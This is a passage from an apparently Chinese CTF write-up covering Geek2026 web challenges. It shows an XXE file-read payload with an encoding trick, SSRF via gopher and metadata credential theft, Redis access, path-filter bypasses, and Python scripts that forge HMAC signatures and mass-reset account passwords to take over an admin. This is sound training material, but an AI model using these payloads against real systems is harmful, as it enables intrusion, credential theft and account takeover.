  <cp:lastModifiedBy>cck</cp:lastModifiedBy>
  <cp:revision>1</cp:revision>
  <dcterms:created xsi:type="dcterms:W3CDTF">2026-11-11T12:50:00Z</dcterms:created>
  <dcterms:modified xsi:type="dcterms:W3CDTF">2026-11-11T12:50:00Z</dcterms:modified>
</cp:coreProperties>
```

回显报错：“文档属性解析异常，请检查文件是否为标准的 docx 格式”。可能是触发了 WAF 。尝试构造无害的 xml 并且将可能的关键词放在注释中：

```xml
<?xml version="1.0" encoding="UTF-8" standalone="yes"?>
<cp:coreProperties xmlns:cp="http://schemas.openxmlformats.org/package/2006/metadata/core-properties" xmlns:dc="http://purl.org/dc/elements/1.1/" xmlns:dcterms="http://purl.org/dc/terms/" xmlns:dcmitype="http://purl.org/dc/dcmitype/" xmlns:xsi="http://www.w3.org/2001/XMLSchema-instance">
  <!-- <!DOCTYPE cp:coreProperties [
    <!ENTITY xxe SYSTEM "file:///etc/passwd">
  ]> -->
  <dc:title></dc:title>
  <dc:subject></dc:subject>
  <dc:creator>ckk</dc:creator>
  <cp:keywords></cp:keywords>
  <dc:description></dc:description>
  <cp:lastModifiedBy>cck</cp:lastModifiedBy>
  <cp:revision>1</cp:revision>
  <dcterms:created xsi:type="dcterms:W3CDTF">2026-11-11T12:50:00Z</dcterms:created>
  <dcterms:modified xsi:type="dcterms:W3CDTF">2026-11-11T12:50:00Z</dcterms:modified>
</cp:coreProperties>
```

并不会触发 WAF ，也就是说后台的处理并不是简单的字符串匹配，尝试进行`UTF-16BE` 编码绕过，结果失败。再次尝试 `BOM-less UTF-16` 编码走私绕过，修改文件如下：

```xml
<?xml version="1.0" encoding="UTF-16BE" standalone="yes"?>
<!DOCTYPE cp:coreProperties [
  <!ENTITY xxe SYSTEM "file:///etc/passwd">
]>
<!-- 以下相同，仅将 <dc:creator>ckk</dc:creator> 改为 <dc:creator>&xxe;</dc:creator>-->
```

并且将文件的编码方式改为 `UTF-16BE` ，用 HEX 编辑器删除前两个字节 `FE FF` 再次打包上传，成功返回 `file:///etc/passwd` 内容，文件读取成功，经过尝试可得 flag 在 `/flag` ，则最终 payload 如下：

```xml
<?xml version="1.0" encoding="UTF-16BE" standalone="yes"?>
<!DOCTYPE cp:coreProperties [
  <!ENTITY xxe SYSTEM "file:///flag">
]>
<cp:coreProperties xmlns:cp="http://schemas.openxmlformats.org/package/2006/metadata/core-properties" xmlns:dc="http://purl.org/dc/elements/1.1/" xmlns:dcterms="http://purl.org/dc/terms/" xmlns:dcmitype="http://purl.org/dc/dcmitype/" xmlns:xsi="http://www.w3.org/2001/XMLSchema-instance">
  <dc:title></dc:title>
  <dc:subject></dc:subject>
  <dc:creator>&xxe;</dc:creator>
  <cp:keywords></cp:keywords>
  <dc:description></dc:description>
  <cp:lastModifiedBy>cck</cp:lastModifiedBy>
  <cp:revision>1</cp:revision>
  <dcterms:created xsi:type="dcterms:W3CDTF">2026-11-11T12:50:00Z</dcterms:created>
  <dcterms:modified xsi:type="dcterms:W3CDTF">2026-11-11T12:50:00Z</dcterms:modified>
</cp:coreProperties>
```

获得 flag ：

 ```plain
成功提取简历作者信息：SYC{a9d6c8d2-cc41-48f2-ae8c-5ad27f67072a}
```

> [!note] 题后记
> 笔者在复盘本题的时候尝试用该 XXE 漏洞去获取题目源码，但是获取到后笔者惊人的发现这道题并没有 WAF ！笔者之前都在跟滚木斗智斗勇？
>
> 经过仔细回想，笔者发现了一个操作失误，在最开始的时候笔者的 `<!DOCTYPE>` 笔误写成了 `<DOCTYPE>` ，这个问题便是导致题目报错的原因，但是笔者当时以为这是 WAF 起作用了并且抛回了模糊报错。在后面的编码走私尝试时，笔者发现了这个笔误，但是顺手改掉了，没有料想到这个实际上是之前报错的罪魁祸首...
>
> 原本以为的该题逻辑是后台分为两个部分，一个是执行函数一个是 WAF 函数，其中执行函数是直接读入原始数据的，但是 WAF 函数可能在读入前进行了 `UTF-8` 解码，于是 `UTF-16BE` 编码在一开始就被抛出错误，但是由于 `BOM-less UTF-16BE` 没有 `BOM` 字节，使得解码器只是解码出一堆乱码而不报错，而后面的 WAF 函数在读取乱码的时候又静默失败，最终导致编码走私成功。真是酣畅淋漓的分析啊。
>
> 然而以上分析只是滚木罢了（恼）

### CloudView

打开后是一个登录界面，尝试注册一个账号然后进行登录，进去后是一个服务端 fetch 图片的服务，看上去是很典型的 SSRF 漏洞。注意到下方的 `render history` 已经给出了两个地址：

```plain
http://metadata:1338/latest/meta-data/ram/security-credentials/
http://127.0.0.1:80
```

先尝试访问 `http://127.0.0.1:80` ，发现返回 `Forbidden host.` 。此事在 [[tsctf-j2026-writeup#MinePortrait（三血）]] 中亦有记载，尝试使用 `http://2130706433:80` 十进制编码绕过，成功获取到一个 php 源码：

```php
<?php
header("Content-Type: text/html; charset=utf-8");
include('flag.php');

$a = $_POST['cmd'] ?? '';
if ($a === 'bigx') {
    echo $flag;
}

show_source(__FILE__);
```

也就是说我们需要通过 SSRF 向该服务发送一个 POST 请求来使得其能够满足该 php 的校验规则，直接用现有的方式肯定是无法传递 POST 参数了，尝试使用 `gopher` 协议：

```
gopher://2130706433:80/_POST%20%2F%20HTTP%2F1.1%0D%0AHost%3A%202130706433%0D%0AContent-Type%3A%20application%2Fx-www-form-urlencoded%0D%0AContent-Length%3A%208%0D%0AConnection%3A%20close%0D%0A%0D%0Acmd%3Dbigx
```

发现报了 `400 Bad Request` ，几番尝试下发现使用 `HTTP/1.0` 不带 `HOST` 头便可以通过（具体原理笔者正在研究）。得到前半段 flag ：`SYC{b429d363-7098-4c8b` 。

接下来是另一条线索 —— `http://metadata:1338/latest/meta-data/ram/security-credentials/` 。打开后只有 `oss-flag-role` 的返回，尝试访问该路由 `https://8080-3386047a-0114-4575-8d11-4edc1279f01f.challenge.ctfplus.cn/?url=http%3A%2F%2Fmetadata%3A1338%2Flatest%2Fmeta-data%2Fram%2Fsecurity-credentials%2Foss-flag-role` ，返回了一些神秘的凭据：

```json
{
  "AccessKeyId": "LTAI8a1305987f2829b6b45bafbc",
  "AccessKeySecret": "f38d274cbbf21d276dfc0a92feb1cd9fca3c9eb85b066a3e66fda37c7f1d127d",
  "Code": "Success",
  "Expiration": "2030-12-31T23:59:59Z",
  "LastUpdated": "2024-01-01T00:00:00Z",
  "SecurityToken": "58a9a9f5162817f05eee09d93513073700e6fe39214b7c032859be04b3154ff8"
}
```

发现主界面有一个 `Credential Exchange` ，点击后有三个输入框，输入凭据后即可获得后半个 flag 。

```plain
SYC{b429d363-7098-4c8b-8d3e-bba8023af170}
```

### 过期文档

使用 `dirsearch` 进行扫描：

![Geek2026 WP & Review](/assets/images/posts/geek2026-wp/01-geek2026-wp-review.png)

发现有大量的 `git` 相关内容，推测很可能的突破点是 Git 泄露。尝试注册一个账号并且登录，发现本地出现了一个名为 `token` 的 cookie ，但是访问管理面板的时候出现 403 ，说明我们需要伪造 token 。先尝试用 `hashcat` 对密钥进行爆破，未果。考虑到有 Git 泄露，则信息可能在 Git 中出现，使用 `git-dumper` 进行本地 Git 仓库重建，尝试查看当前的所有文件：

```bash
git ls-tree -r HEAD
100644 blob 03bd4129be5a0c6b906b3f7d240ff9363b227c5c    .gitignore
100755 blob 4e52655e24a18c7929726bd0ecfe018ef776cdd8    app.py
100755 blob c1ceea3ba67de57c868225d9ea1ff5d4d72376af    requirements.txt
100755 blob 4c57b8673a91d3756dd52e1095d8394f9d96d5b2    static/style.css
100755 blob 6c41e7cd37261cd77fe96322f3b4bd15d0e55fcc    templates/admin.html
100755 blob 7df62517bb2da86db5fca523279ff78a76145371    templates/error.html
100755 blob 99d55d2a0a39b6e671015fae1c3c2e17f605992a    templates/home.html
100755 blob adc871d10c7962a356e8b430edeb3fa494bceb2c    templates/login.html
100755 blob 542d027d59181563b5083908e08e9a30684b28c8    templates/register.html
```

查看 `app.py` ，可以发现伪造的目标是将 `role` 字段改为 `root` ：

```python
def admin():
    p = get_payload()
    if not p or p.get("role") != "root":
        return render_template("error.html", msg="who are you?"), 403
    return render_template("admin.html")
```

但是我们的 `SECRET_KEY` 被放在了环境变量中，目前没有任意文件读也无任意代码执行，无法获取具体内容，考虑查看 Git 历史：

![Geek2026 WP & Review-1](/assets/images/posts/geek2026-wp/02-geek2026-wp-review-1.webp)

可以知道某次 `commit` 将存放密钥的 `.env` 删去了以后改为从环境变量里读取，尝试读取历史记录里的 `.env` ：

```diff
@@ -1 +0,0 @@
-JWT_SECRET=Syc_g1t_hist0ry_2026
```

发现了 JWT 密钥，于是可以伪造 JWT ，从而进入后台。后台是一个 `gopher` 服务，可以输入 `gopher://` 协议来 fetch 服务器内容。目前我们并没有得到任何的有用的 IP 地址，进行常见端口扫描：

| 端口                     | 服务                | 协议类型       | Banner 行为        | 探测 payload(gopher path)                 | 命中特征                                           |
| ---------------------- | ----------------- | ---------- | ---------------- | --------------------------------------- | ---------------------------------------------- |
| 6379                   | Redis             | RESP 文本    | client-first(静默) | `PING%0d%0a`                            | `+PONG`;`INFO server` 返回 `$N` + `# Server` 键值块 |
| 80/8080/5000/8000/3000 | Web 应用            | HTTP 文本    | client-first     | `GET%20/%20HTTP/1.0%0d%0a%0d%0a`        | `HTTP/1.x` 状态行 + 响应头                           |
| 11211                  | Memcached         | 文本         | client-first     | `version%0d%0a`                         | `VERSION x.y.z`                                |
| 25                     | SMTP              | 文本         | **server-first** | 空(`/_`)                                 | `220 xxx ESMTP ...`                            |
| 21                     | FTP               | 文本         | **server-first** | 空(`/_`)                                 | `220 xxx FTP ...`                              |
| 2375/2376              | Docker Engine API | HTTP(JSON) | client-first     | `GET%20/version%20HTTP/1.0%0d%0a%0d%0a` | JSON(含 `"Version":` 与 `"ApiVersion":`)         |
| 9001                   | Supervisor        | HTTP       | client-first     | `GET%20/%20HTTP/1.0%0d%0a%0d%0a`        | HTML 控制台或 401                                  |
| 70                     | Gopher            | 文本         | client-first     | `x`                                     | 通常无回显,仅以 200/Errno 判定                          |
Banner 行为说明:
- **server-first**:TCP 连接建立后服务端主动发送 banner,客户端无需先发送数据即可完成指纹识别
- **client-first**:服务端静默等待命令,需主动发送协议合法报文才能获得响应

可以发现存在 Redis 服务，尝试进行查询键 `gopher://127.0.0.1:6379/_KEYS%20*%0d%0a` ：

```plain
*1
$4
flag
```

查询 `flag` 键 `gopher://127.0.0.1:6379/_GET%20flag%0d%0a` ：

```plain
$41
SYC{3eede0b6-6c47-4c79-bb31-82aa56185903}
```

### 春天の路

题目有一个附件，里面是一个简单的 Spring Boot 服务源码，定位到 `AdminController.java` 可以知道我们的目标是访问 `/admin/flag` ，定位到 `SecurityFilter.java` 的 `SecurityFilter` 类，可以知道对于我们访问的路径，会被以下规则过滤后执行：

```java
public class SecurityFilter implements Filter {

    @Override
    public void doFilter(ServletRequest request, ServletResponse response, FilterChain chain)
            throws IOException, ServletException {
        
        HttpServletRequest req = (HttpServletRequest) request;
        HttpServletResponse res = (HttpServletResponse) response;
        
        String rawUri = req.getRequestURI();
        
        try {
            String uri = URLDecoder.decode(rawUri, "UTF-8");
            
            uri = uri.replaceAll("/+", "/");

            if (uri.endsWith(".css") || uri.endsWith(".js") || uri.endsWith(".png") || uri.endsWith(".ico")) {
                chain.doFilter(request, response);
                return;
            }

            if (uri.startsWith("/admin/")) {
                res.setStatus(401);
                res.setContentType("application/json;charset=UTF-8");
                res.getWriter().write("{\"status\": \"error\", \"message\": \"Unauthorized access\"}");
                return;
            }

            chain.doFilter(request, response);
            
        } catch (Exception e) {
            res.setStatus(400);
            res.getWriter().write("Bad Request");
        }
    }
}
```

源码的校验规则比较简单，可以有多种绕过方式。

首先其有一个四种静态文件直接放过的判断分支，并且在 `startsWith("/admin/")` 的前面。也就是说我们可以不用管路径前面的绕过，只需考虑结尾以这些后缀名结尾即可。由于我们要访问的是单纯的路径而本身不带后缀名，直接以后缀名结尾会去找如 `flag.css` 的文件而导致 `404 Not Found` 。可以使用 `;` 来让后面的后缀名部分不属于路径名的一部分，而是属于 `flag` 路径段的参数，从而访问到目标 —— `/admin/flag;.css` 。

第二种方法，当我们不考虑后缀名绕过，则考虑让 `startsWith("/admin/")` 失配，可以采用 `/admin;/flag` ，这样子相当于传递 `/admin/flag` ，其中给 `admin` 段传递了 0 个参数。在保证 url 解析的同时绕过了基于字符串的匹配。

> 这里的 `;` 绕过来源于 url 规范中的“**路径段参数**”规则，具体来说就是对于 `/admin;a=1/flag;b=2` ，会将 `a=1` 这一参数传给 `admin` 路径段，`b=2` 这一参数传给 `flag` 路径段，而路径段参数在解析的时候会被先剥离掉单独处理从而导致实际路径为 `/admin/flag` 。
> 
> 我们可以在相关规范（[Jakarta Servlet Specification 6.0](https://jakarta.ee/specifications/servlet/6.0/jakarta-servlet-spec-6.0.html#uri-path-canonicalization)）中找到对路径段参数的处理：
> 
> Any segment containing the `";"` character is split at the first occurrence of `";"`. The segment is replaced by the character sequence preceding the `";"`. The characters following the `";"` are considered path parameters and may be preserved by the container for later decoding and/or processing (eg `jsessionid`).

### gateway_dashboard（未解出）

先进行信息搜集，进行 `dirsearch` ：

![Geek2026 WP & Review-2](/assets/images/posts/geek2026-wp/03-geek2026-wp-review-2.png)

依旧是 git 泄露，但与 _过期文档_ 不同的是从结果中我们可以看出来，诸如 `/.git/HEAD` 之类的都被 `404` 了，所以拉下来的仓库无法直接进行 `git ls-tree -r HEAD` 。但是在结果中可以看出来 `/.git/objects/info/packs` 路径是 `200` 的，访问后显示一下内容：

```plain
P pack-42f4833c7a4f10ff6846eac285633ee7ccd8d01e.pack
```

访问 `/.git/objects/pack/pack-42f4833c7a4f10ff6846eac285633ee7ccd8d01e.pack` 和 `/.git/objects/pack/pack-42f4833c7a4f10ff6846eac285633ee7ccd8d01e.idx` 成功获取到仓库所在的包，在本地重建后就可以查看里面的内容了（重建的过程借助了 agent 的力量，还在努力研究其中的原理）。先查看当前 git 中有什么：

```plain
100644 blob 0b86405c8603d47587b7afd9087823d0226b86dc    .dockerignore
100644 blob 3ab12077c9c8c61057b244a69d38529621ab22f7    .env.example
100644 blob 7809b428076c332e326842a7012294c75f500fe8    .gitignore
100644 blob 51e776e4f272a8e62be7eb2d0baf3174c4d8b2c0    Dockerfile
100644 blob 271c9c0f0f41f2c4a9534a17297863cd29a51d63    app/Filter.php
100644 blob 02edf7e7d7799c70be68ba93a576039bb1b532b7    app/Signer.php
100644 blob 32685adf6074fa2696928e73ab5f63da80baaba9    app/Upstream.php
100644 blob 41163f3cb57bf3e63990c8e31fc740f9dd4667eb    app/bootstrap.php
100644 blob 126f34807f9e6bbba9bdc6d29cd14e1845765bad    docker-compose.yml
100644 blob fb062ce98529cb4a9be068518d46b473abdad04e    public/.htaccess
100644 blob 4954d16396d09a13e274c6ca510ee3a997714c05    public/index.php
100644 blob 9023b3aca04079c3b35853871497117aeb9b7495    public/static/app.css
100644 blob b5195b316ef3ac712b4d7d7a0409e2ce1c73cbcd    public/static/app.js
100644 blob 9a4bb9b907f8ec99e6816365243829bf0b316f1e    views/console.php
```

顺便看一下提交记录，发现里面有一个记录十分可疑：

```plain
public/.env  | 7 -------
```

`.env` 文件被删除，一般都是有密钥什么的在里面，立刻查看：

```diff
diff --git a/public/.env b/public/.env
deleted file mode 100644
index 379ed53..0000000
--- a/public/.env
+++ /dev/null
@@ -1,7 +0,0 @@
-# Local development configuration for the access gateway.
-#
-# This file is read by the gateway only when the corresponding process
-# environment variable is missing.
-
-GATEWAY_SECRET=gw_7f3a91c25e8b4d60a1c93f7e2b845d1e
-DASHBOARD_UPSTREAM=http://dashboard:3000
\ No newline at end of file
```

得到了一个密钥 `GATEWAY_SECRET` ，但是目前还不知道有什么用。继续依次审计源码，`app/Filter.php` 里面实现了针对 SQL 注入的黑名单机制，可以看出这个黑名单实现的非常的水，而且还是用大小写敏感的 `strpos()` 实现的，只需用诸如 `sElEcT` 就可以绕过关键词匹配了。当然这题的重点并不在这里。

```php
private const BLOCKED = [
    'select',
    'union',
    'insert',
    'update',
    'delete',
    'drop',
    'sleep',
    'pg_sleep',
    'benchmark',
    'information_schema',
    '--',
    '/*',
];
public static function blockedTerm(string $body): ?string
{
    foreach (self::BLOCKED as $term) { if (strpos($body, $term) !== false) { return $term; } }
    return null;
}
```

从主页的 `Notes` 可以得到：**Gateway signature required for every `/api/` call** 。也就是说我们先要解决签名的问题，审计 `app/Signer.php` ：

```php
/* Signer.php */

public const MAX_DRIFT = 300;
// signature = base64url(HMAC_SHA256(ts . "\n" . path . "\n" . rawBody, secret))
public static function compute(string $path, string $body, string $ts, string $secret): string
{
    $mac = hash_hmac('sha256', $ts . "\n" . $path . "\n" . $body, $secret, true);
    return rtrim(strtr(base64_encode($mac), '+/', '-_'), '=');
}
public static function validate(string $path, string $body, string $ts, string $sig): bool
{
    if ($ts === '' || $sig === '' || !ctype_digit($ts)) {
        return false;
    }
    if (abs(time() - (int) $ts) > self::MAX_DRIFT) {
        return false;
    }
    $secret = cfg('gateway_secret');
    if ($secret === '') {
        return false;
    }
    return hash_equals(self::compute($path, $body, $ts, $secret), $sig);
}
```

其中给出了签名的计算方式，以及两个关键点：时间戳不能与服务端差超过 `300s` ，另外还有就是签名所需要的密钥正是我们之前得到的 `gateway_secret` 。

再审计 `public/index.php` ：

```php
$ts  = (string) ($_SERVER['HTTP_X_GATEWAY_TS'] ?? '');
$sig = (string) ($_SERVER['HTTP_X_GATEWAY_SIGN'] ?? '');
```

得到了时间戳与签名所要存在的位置，根据获得的信息伪造请求头后向服务端发起请求：

```python
import base64, hashlib, hmac, json, time
import requests

BASE   = 'https://10086-85bfa0b0-223a-4f73-a2fa-483ba9d41fa8.challenge.ctfplus.cn'
SECRET = 'gw_7f3a91c25e8b4d60a1c93f7e2b845d1e'

def call(method, path, obj=None, sid=None):
    body = b'' if obj is None else json.dumps(obj, separators=(',', ':')).encode()
    ts  = str(int(time.time()))
    mac = hmac.new(SECRET.encode(),
                   (ts + '\n' + path.rstrip('/') + '\n').encode() + body,
                   hashlib.sha256).digest()
    sig = base64.urlsafe_b64encode(mac).rstrip(b'=').decode()

    headers = {'Content-Type': 'application/json',
               'X-Gateway-Ts': ts, 'X-Gateway-Sign': sig}
    if sid:
        headers['X-Metabase-Session'] = sid
    return requests.request(method, BASE + path, data=body, headers=headers,
                            verify=False, timeout=25)

print(call('POST', '/api/session/login', {}).text)
```

结果是：

```python
{"errors":{"password":"Invalid email or password."}}
```

而主页中没有带签名的报错是 `{"error":"invalid gateway signature"}` ，说明签名层被绕过去了。接下来是登录，我们并没有什么可以直接登进去的账号密码，但是注意到在 `views/console.php` 中有记载：`and the raw escape hatch is what the identity pipeline uses when it already resolved a value during an earlier hop.` ，暗示说 `/api/session/reset_password` 的所谓 `{"raw":"42"}` 代表着已经在上层鉴权过了，在调用该接口的时候可以不再鉴权，于是我们可以猜测 `<one-time token>` 并非必需的，尝试访问该路由：

```python
call('POST', '/api/session/reset_password', {"user-id":{"raw":"1"}})
```

成功返回了账号密码甚至还有 `token` ：

```json
{"account":{"id":1,"email":"ada.lindqvist@example.com"},"reset_token":"39352b114e05cf6dac6bf91b8107950e4782f649a3fcde0f","expires_in":900}
```

那么接下来就重置密码（这里的密码至少要八位）：

```python
call('POST', '/api/session/password', {"token":"39352b114e05cf6dac6bf91b8107950e4782f649a3fcde0f","password":"12345678"}
```

```json
{"status":"password updated"}
```

登录，获得了账号的 id ：

```python
call('POST', '/api/session/login', {"email":"ada.lindqvist@example.com","password":"12345678"})
```

```json
{"id":"27d0ffce017301368f56c4e7cd3ff9ab880faed60f1564de","email":"ada.lindqvist@example.com"}
```

最后只剩下一个管理员接口，管理员接口接收一个主机字段、一个版本字段和一个路径字段，有点像 SSRF ，查看 git 里的 `docker-compose.yml` ：

```yml
# Internal reporting service. The console's datasource prober is the only
# thing that talks to it, and it is never published.
flagd:
  build: ./flagd
  image: geek2026/gateway_dashboard_flagd:1.0.0
  expose:
    - "8080"
```

也就是说我们要向 `./flagd:8080` 去进行 SSRF 。接下来扫描所有可能的账号，尝试用其登录管理员接口先对 `./flagd:8080/` 进行请求 ，在下方的 `Notes` 中有提到 `Sessions travel in the X-Metabase-Session header.` ，经过尝试后知道要把账号的 `id` 放在请求头的 `X-Metabase-Session` 字段中：

```python
import base64, hashlib, hmac, json, time
import requests

BASE = 'https://10086-85bfa0b0-223a-4f73-a2fa-483ba9d41fa8.challenge.ctfplus.cn'
SECRET = 'gw_7f3a91c25e8b4d60a1c93f7e2b845d1e'
UA = {'User-Agent': 'Mozilla/5.0', 'Content-Type': 'application/json'}

def call(path, obj, sid=None):
    body = json.dumps(obj, separators=(',', ':')).encode()
    ts = str(int(time.time()))
    mac = hmac.new(SECRET.encode(), (ts + '\n' + path + '\n').encode() + body,
                   hashlib.sha256).digest()
    h = dict(UA, **{'X-Gateway-Ts': ts,
                    'X-Gateway-Sign': base64.urlsafe_b64encode(mac).rstrip(b'=').decode()})
    if sid: h['X-Metabase-Session'] = sid
    return requests.post(BASE + path, data=body, headers=h, verify=False,
                         timeout=20, allow_redirects=False)

for uid in range(1, 5000):
    r = call('/api/session/reset_password', {'user-id': {'raw': str(uid)}})
    if r.status_code == 400:
        print(f'{uid}: 400 停止'); break
    if r.status_code != 200:
        print(f'{uid}: {r.status_code} {r.text[:60]}'); break

    email, tok = r.json()['account']['email'], r.json()['reset_token']
    pw = '12345678'
    call('/api/session/password', {'token': tok, 'password': pw})
    r2 = call('/api/session/login', {'email': email, 'password': pw})
    sid = r2.json().get('id') if r2.status_code == 200 else None
    if not sid:
        print(f'{uid}: {email} 登录失败'); continue

    r3 = call('/api/datasource/test', {'host': 'flagd', 'port': 8080, 'path': '/'}, sid)
    if r3.status_code == 403:
        print(f'{uid}: {email} 非管理员')
    else:
        print(f'{uid}: {email} ★管理员\n{r3.text}')
        break
```

最终得到了 `uid=31` 是管理员：

```json
31: s.whitfield@example.com ★管理员
{"target":"http:\/\/flagd:8080\/","ok":true,"status":200,"body":"{\"service\": \"flagd\", \"version\": \"1.0.0\", \"endpoints\": [\"\/health\", \"\/flag\"]}","error":""}
```

可以知道有两个接口，一个正是我们要的 `/flag` 接口，于是使用 `uid=31` 进行访问：

```python
import base64, hashlib, hmac, json, time
import requests

BASE = 'https://10086-85bfa0b0-223a-4f73-a2fa-483ba9d41fa8.challenge.ctfplus.cn'
SECRET = 'gw_7f3a91c25e8b4d60a1c93f7e2b845d1e'
UA = {'User-Agent': 'Mozilla/5.0', 'Content-Type': 'application/json'}

def call(path, obj, sid=None):
    body = json.dumps(obj, separators=(',', ':')).encode()
    ts = str(int(time.time()))
    mac = hmac.new(SECRET.encode(), (ts + '\n' + path + '\n').encode() + body,
                   hashlib.sha256).digest()
    h = dict(UA, **{'X-Gateway-Ts': ts,
                    'X-Gateway-Sign': base64.urlsafe_b64encode(mac).rstrip(b'=').decode()})
    if sid: h['X-Metabase-Session'] = sid
    return requests.post(BASE + path, data=body, headers=h, verify=False,
                         timeout=20, allow_redirects=False)

ADMIN = 31
PW    = 'Pw31!aZ9k4'
FLAGD = {'host': 'flagd', 'port': 8080}

d   = call('/api/session/reset_password', {'user-id': {'raw': str(ADMIN)}}).json()
em  = d['account']['email']
call('/api/session/password', {'token': d['reset_token'], 'password': PW})
sid = call('/api/session/login', {'email': em, 'password': PW}).json()['id']
print('session:', em, sid)

r = call('/api/datasource/test', dict(FLAGD, path='/flag'), sid)
print(r.json())
```

最终得到 flag ：

```json
{'target': 'http://flagd:8080/flag', 'ok': True, 'status': 200, 'body': '{"flag": "SYC{61c56d74-6aed-4758-8cf9-572032aaed7d}"}', 'error': ''}
```

### (unsolved) pickle_40k

> 这题使用 agent 做出来了，但是由于学习较浅，还未很好地完成复盘，且对 pickle 的理解仍然不够，所以难以独立复现一次解题过程来写下 wp ，或许后面会单独出一篇博客（？

## Misc

### 美味旅途

ds 直接耍起，识图功能得到这是成都的「恭嘿GONGHEY 香港食堂」（也称「恭嘿·香港小食堂」），仔细观察纸巾，上方的确有 `G` `H` 字样，大致符合结果，其位于成都市武侯区芳沁街70号，则为 **SYC{wuhou_fangqin_70}** 。

### 好多的骆驼

显然是 base100 编码，随波逐流进行解码后出现一个 `35333539343337423737363835393546364533303734354636323334333533333336333435463632333336333334373537333333354633313330333035463331373335463632333136373637333337323744` ，再次进行随波逐流，在结果中找到一个出现了字母的结果是 base16 解码的：`5359437B7768595F6E30745F6234353336345F623363347573335F3130305F31735F6231676733727D` ，再次随波逐流在 base16 解码中得到 `SYC{whY_n0t_b45364_b3c4us3_100_1s_b1gg3r}` 。

### ez_office（未解出）

打开文档，有一个 base64 编码的内容 `U1lDe3cwcmRfeG1MXw==` ，解码后得到第一部分 flag ：`SYC{w0rd_xmL_` 。
